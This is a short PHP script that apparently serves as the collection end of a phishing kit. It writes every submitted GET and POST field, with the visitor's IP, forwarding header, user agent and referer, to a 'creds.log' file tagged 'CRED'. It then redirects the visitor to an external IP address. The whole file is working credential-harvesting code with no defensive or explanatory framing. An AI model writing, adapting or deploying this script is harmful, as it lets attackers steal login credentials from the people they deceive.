<?php
$t=isset($_REQUEST['t'])?$_REQUEST['t']:'-';
$f=dirname(__FILE__).'/creds.log';
$ip=isset($_SERVER['REMOTE_ADDR'])?$_SERVER['REMOTE_ADDR']:'-';
$xff=isset($_SERVER['HTTP_X_FORWARDED_FOR'])?$_SERVER['HTTP_X_FORWARDED_FOR']:'-';
$ua=isset($_SERVER['HTTP_USER_AGENT'])?$_SERVER['HTTP_USER_AGENT']:'-';
$ref=isset($_SERVER['HTTP_REFERER'])?$_SERVER['HTTP_REFERER']:'-';
$d=array();
foreach($_POST as $k=>$v){ $d[]='POST.'.$k.'='.$v; }
foreach($_GET as $k=>$v){ $d[]='GET.'.$k.'='.$v; }
$line=date('c')." CRED t=$t ip=$ip xff=$xff ua=$ua ref=$ref data=".implode(' | ',$d)."\n";
@file_put_contents($f,$line,FILE_APPEND);
header('Location: https://69.63.64.52:9000/');
